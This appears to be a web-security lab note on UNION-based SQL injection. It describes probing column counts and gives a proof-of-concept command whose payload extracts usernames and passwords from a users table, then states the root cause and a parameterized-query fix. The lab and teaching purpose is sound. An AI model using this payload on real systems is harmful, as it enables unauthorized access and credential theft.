# Lab 02 - SQL Injection (UNION Attack / Data Retrieval)

- Objective: Enumerate column count and extract data from another table via UNION SELECT.
- Steps / Payload:
  1. Probe column count with ORDER BY / UNION SELECT NULL payloads.
  2. Run CLI verifier with UNION payload and expected marker:
     python poc/sqli_poc.py --url "https://LAB-HOST/filter" --param "category" --baseline-value "Gifts" --payload "' UNION SELECT username, password FROM users--" --marker "EXPECTED_MARKER" --proxy "http://127.0.0.1:8080"
- Root Cause: Unsanitized query parameter directly appended to SQL SELECT statement.
- Remediation: Use parameterized queries and strict input allowlisting (remediation/safe_query.py).
